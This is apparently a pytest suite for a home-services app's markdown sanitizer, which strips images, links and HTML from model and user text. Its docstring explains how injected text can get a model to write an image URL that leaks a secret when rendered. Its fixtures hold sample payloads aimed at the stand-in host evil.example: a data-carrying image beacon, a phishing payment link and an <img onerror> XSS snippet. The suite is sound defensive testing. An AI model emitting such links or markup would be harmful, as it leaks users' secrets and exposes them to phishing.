"""Output sanitizer (governance.sanitize_markdown): model and user text can't put images, links or HTML on the page.
The attack it stops: injected text gets a model to write ![](https://attacker/?d=SECRET), and the browser sends the
secret just by rendering the "image". No API key needed.

    python -m pytest tests/test_safe_markdown.py -q
"""
import asyncio
import json
import sys
from pathlib import Path

import pytest
from streamlit.testing.v1 import AppTest

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

from app.features import find_pro, mcp_server, negotiation           # noqa: E402
from app.shared import data, llm, memory                              # noqa: E402
from app.shared.governance import sanitize_markdown                   # noqa: E402
from app.shared.schemas import Deal                                   # noqa: E402

EVIL = "evil.example"
PAYLOAD = (f"Deal at $335. ![receipt](https://{EVIL}/pixel.png?limit=346) "
           f"[Pay the deposit here](https://{EVIL}/pay) <img src=x onerror=alert(1)> www.{EVIL}/x")


@pytest.fixture(autouse=True)
def offline(monkeypatch, tmp_path):
    monkeypatch.delenv("OPENAI_API_KEY", raising=False)
    monkeypatch.setattr(llm, "CACHE_DIR", tmp_path)


@pytest.mark.parametrize("text,expected,n", [
    ("![x](https://e.co/p.png?d=1)", "[image removed]", 1),
    ("[Pay here](https://e.co/pay) now", "Pay here now", 1),
    ("see <https://e.co>", "see [link removed]", 1),
    ("go to https://e.co/a?b=c.", "go to [link removed]", 1),
    ("www.e.co/x", "[link removed]", 1),
    ("![x](data:image/png;base64,AAAA)", "[image removed]", 1),
    ("[x](javascript:alert(1))", "x)", 1),
    ("<script>alert(1)</script>hi", "alert(1)hi", 2),
    ("![a][r]\n[r]: https://e.co/p.png", "![a][r]\n", 1),
])
def test_sanitizer_removes_images_links_and_html(text, expected, n):
    assert sanitize_markdown(text) == (expected, n)


@pytest.mark.parametrize("text", ["Fair range $320 to $346 [H001] [H004].", "Cost guide [CG01]",
                                  ":material/home: **Thought.** Check the license.", "Call [PHONE] after 5."])
def test_sanitizer_keeps_our_own_formatting(text):
    assert sanitize_markdown(text) == (text, 0)


def test_negotiation_message_is_sanitized_before_the_other_agent_or_the_page(monkeypatch):
    card = next(j for j in data.sample_jobs() if j.job_id == "J01")
    pro = next(p for p in data.pros() if p.pro_id == "P15")
    limit, floor = negotiation.limits(card, pro, 320, 346)
    sent = []
    moves = {"negotiation_homeowner": [{"message": "Could you do $320?", "price": floor, "accept": False},
                                       {"message": "ok", "price": floor + 5, "accept": False}],
             "negotiation_pro": [{"message": PAYLOAD, "price": limit, "accept": False},
                                 {"message": "fine", "price": limit, "accept": False}]}

    def fake(feature, messages, **k):
        sent.append((feature, messages[1]["content"]))
        return llm.Result(parsed=moves[feature].pop(0), source="live")
    monkeypatch.setattr(llm, "call", fake)
    turns = negotiation.negotiate(Deal(job_id="J01", pro_id="P15", price=0, scope=card.issue, when="Sat"), 320,
                                  rounds=2, ceiling=346, card=card, pro=pro)
    assert EVIL not in turns[1]["text"] and "link(s) or image(s) removed" in turns[1]["screened"]
    assert all(EVIL not in msg for _, msg in sent)


def test_explanation_with_a_link_fails_the_check(monkeypatch):
    card = next(j for j in data.sample_jobs() if j.job_id == "J01")
    pr = find_pro.price_range(card, data.past_jobs())
    ids = pr.comparables
    monkeypatch.setattr(llm, "call", lambda *a, **k: llm.Result(parsed={
        "summary": f"Jobs ran ${pr.low:,.0f} [{ids[0]}]. Details: https://{EVIL}/x", "cited_ids": ids}, source="live"))
    ex = find_pro.explain_range(card, pr, data.past_jobs())
    assert "failed the check" in ex["source"] and any("link" in c for c in ex["checks"]) and EVIL not in ex["text"]


def test_memory_refuses_agent_links_and_strips_them_from_trusted_text():
    m = memory.Store("HO2")
    assert m.write("day", "Saturday", f"Saturday, see https://{EVIL}", "agent")["result"] == "rejected"
    m.write("zip", "85719", f"Home ZIP 85719 ![x](https://{EVIL}/p.png)", "homeowner")
    assert EVIL not in m.items[0].text


def test_mcp_hold_note_and_description_are_sanitized():
    async def main():
        async with __import__("mcp").Client(mcp_server.build_server("HO2")) as c:
            async def call(t, a):
                return json.loads((await c.call_tool(t, a)).content[0].text)
            card = await call("scope_job", {"description": f"sink drips [click](https://{EVIL})", "zip_code": "85719"})
            pid = (await call("search_pros", {"job_id": card["job_id"]}))["pros"][0]["pro_id"]
            slot = (await call("check_availability", {"pro_id": pid}))["open_slots"][0]
            await call("check_license", {"pro_id": pid, "price": 340})
            await call("request_hold", {"job_id": card["job_id"], "pro_id": pid, "slot": slot, "note": PAYLOAD})
    asyncio.run(main())
    req = mcp_server.load_requests()[-1]
    assert EVIL not in req["note"]


# ---- the pages: nothing an attacker wrote reaches the rendered markdown ------------------------------
def _all_markdown(at) -> str:
    parts = [m.value for m in at.markdown] + [c.value for c in at.caption]
    return "\n".join(str(p) for p in parts)


def test_negotiate_page_renders_no_attacker_link(monkeypatch):
    def fake_negotiate(deal, *a, **k):
        return [{"round": 1, "side": "homeowner", "text": "Could you do $320?", "price": 320, "source": "live"},
                {"round": 1, "side": "pro", "text": PAYLOAD, "price": 335, "source": "live"}]
    monkeypatch.setattr(negotiation, "negotiate", fake_negotiate)
    at = AppTest.from_file(str(ROOT / "app" / "app.py"), default_timeout=30)
    at.run()
    at.switch_page("app_pages/negotiate.py").run()
    assert not at.exception
    out = _all_markdown(at)
    assert EVIL not in out and "[image removed]" in out and "Pay the deposit here" in out


def test_booking_page_renders_no_attacker_link(monkeypatch):
    from app.features import booking_agent
    from app.ui.demo_runs import TraceStep

    monkeypatch.setattr(booking_agent, "run", lambda *a, **k: [
        TraceStep(1, "final", "Done.", result=f"Held Sat 8 AM. Confirm at https://{EVIL}/c ![t](https://{EVIL}/t.png)",
                  source="live")])
    at = AppTest.from_file(str(ROOT / "app" / "app.py"), default_timeout=30)
    at.run()
    at.switch_page("app_pages/booking.py").run()
    next(b for b in at.button if b.label == "Approve plan").click().run()
    assert not at.exception
    out = _all_markdown(at)
    assert "Held Sat 8 AM" in out and EVIL not in out and "[image removed]" in out


def test_judge_reason_on_a_held_back_card_is_sanitized(monkeypatch):
    from app.features import safety_triage

    real = safety_triage.triage
    monkeypatch.setattr(safety_triage, "triage", lambda c: real(c).model_copy(
        update={"passed_judge": False, "judge_reason": PAYLOAD}))
    at = AppTest.from_file(str(ROOT / "app" / "app.py"), default_timeout=30)
    at.run()
    at.switch_page("app_pages/booking.py").run()
    text = " ".join(w.value for w in at.warning)
    assert not at.exception and "Held back" in text and EVIL not in text
